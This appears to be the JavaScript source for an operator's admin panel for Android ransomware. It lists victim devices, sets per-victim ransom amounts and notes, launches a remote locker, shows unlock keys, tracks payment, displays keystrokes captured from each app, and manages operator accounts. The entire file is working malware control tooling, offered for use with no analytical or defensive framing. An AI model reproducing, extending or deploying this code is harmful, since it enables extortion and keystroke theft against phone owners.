const api = (p, o = {}) => fetch('/admin/api' + p, {
  credentials: 'same-origin',
  headers: { 'Content-Type': 'application/json' },
  ...o
}).then(r => r.ok ? r.json() : Promise.reject(r.status))

document.getElementById('go').onclick = async () => {
  try {
    await api('/login', {
      method: 'POST',
      body: JSON.stringify({
        email: document.getElementById('email').value.trim(),
        passkey: document.getElementById('pass').value
      })
    })
    boot()
  } catch { document.getElementById('err').textContent = 'Wrong email or passkey' }
}

document.getElementById('out').onclick = async e => {
  e.preventDefault(); await api('/logout', { method: 'POST' }); location.reload()
}

document.querySelectorAll('nav a[data-tab]').forEach(a => a.onclick = e => {
  e.preventDefault(); render(a.dataset.tab)
})

async function boot() {
  try {
    await api('/me')
    document.getElementById('login').hidden = true
    document.getElementById('app').hidden = false
    render('devices')
  } catch { }
}

async function render(tab) {
  if (tab === 'devices') return renderDevices()
  renderAdmins()
}

async function renderDevices() {
  const s = await api('/stats')
  document.getElementById('stats').innerHTML =
    `<b>${s.total}</b> devices · <b>${s.locked}</b> locked · <b>${s.paid}</b> paid`
  const rows = await api('/devices')
  document.getElementById('view').innerHTML = `<table>
    <tr><th>Email</th><th>Model</th><th>Status</th><th>Owed</th><th>Seen</th></tr>
    ${rows.map(d => `<tr data-id="${d.id}">
      <td>${d.email || '—'}</td><td>${d.model || '—'}</td>
      <td>${d.is_admin ? '<span class="badge amber">admin</span>' : ''}
          ${d.locked ? '<span class="badge red">locked</span>' : ''}
          ${d.paid ? '<span class="badge green">paid</span>' : ''}</td>
      <td>${d.ransom_amount ? d.ransom_currency + ' ' + d.ransom_amount : '—'}</td>
      <td>${new Date(d.last_seen).toLocaleString()}</td></tr>`).join('')}
  </table>`
  document.querySelectorAll('tr[data-id]').forEach(tr =>
    tr.onclick = () => openDevice(tr.dataset.id))
}

async function openDevice(id) {
  const d = await api('/devices/' + id)
  const keys = await api(`/devices/${id}/keys`)
  document.getElementById('view').innerHTML = `
    <h2>${d.email || 'no email'}</h2>
    <p>${d.manufacturer} ${d.model} · Android ${d.android_version}</p>
    ${d.is_admin ? '<p class="badge amber">ADMIN — immune</p>' : ''}
    <h3>Ransom</h3>
    <input id="amt" type="number" value="${d.ransom_amount || ''}" placeholder="Amount">
    <input id="cur" value="${d.ransom_currency || 'NGN'}" placeholder="Currency">
    <textarea id="note" rows="5" placeholder="Note for this victim">${d.ransom_note || ''}</textarea>
    <button id="save">Save note</button>
    <button id="lock">Launch locker</button>
    ${d.locked ? `<p>Key: <b>${d.unlock_key}</b></p><button id="unl">Unlock</button>` : ''}
    <button id="paid">${d.paid ? 'Mark unpaid' : 'Mark paid'}</button>
    <h3>Keystrokes</h3>
    <pre>${keys.map(k => `[${k.app_package}] ${k.content}`).join('\n') || 'none'}</pre>
    <button id="back">Back</button>`

  document.getElementById('back').onclick = () => render('devices')
  document.getElementById('save').onclick = () => api('/devices/' + id, {
    method: 'PATCH',
    body: JSON.stringify({
      ransom_amount: Number(document.getElementById('amt').value) || null,
      ransom_currency: document.getElementById('cur').value,
      ransom_note: document.getElementById('note').value
    })
  })
  document.getElementById('lock').onclick = async () => {
    const r = await api(`/devices/${id}/lock`, { method: 'POST' })
    alert('Locked. Key: ' + r.key); openDevice(id)
  }
  document.getElementById('unl')?.addEventListener('click', async () => {
    await api(`/devices/${id}/unlock`, { method: 'POST' }); openDevice(id)
  })
  document.getElementById('paid').onclick = async () => {
    await api('/devices/' + id, { method: 'PATCH', body: JSON.stringify({ paid: !d.paid }) })
    openDevice(id)
  }
}

async function renderAdmins() {
  const list = await api('/admins')
  document.getElementById('view').innerHTML = `
    <h2>Admins</h2>
    <input id="newmail" placeholder="email@example.com">
    <button id="add">Grant admin</button>
    <table><tr><th>Email</th><th>Granted</th><th></th></tr>
    ${list.map(a => `<tr><td>${a.email}</td>
      <td>${new Date(a.granted_at).toLocaleDateString()}</td>
      <td>${a.active ? `<button data-del="${a.email}">Revoke</button>` : 'revoked'}</td></tr>`).join('')}
    </table>`
  document.getElementById('add').onclick = async () => {
    await api('/admins', {
      method: 'POST',
      body: JSON.stringify({ email: document.getElementById('newmail').value })
    })
    renderAdmins()
  }
  document.querySelectorAll('[data-del]').forEach(b => b.onclick = async () => {
    await api('/admins/' + b.dataset.del, { method: 'DELETE' }); renderAdmins()
  })
}

boot()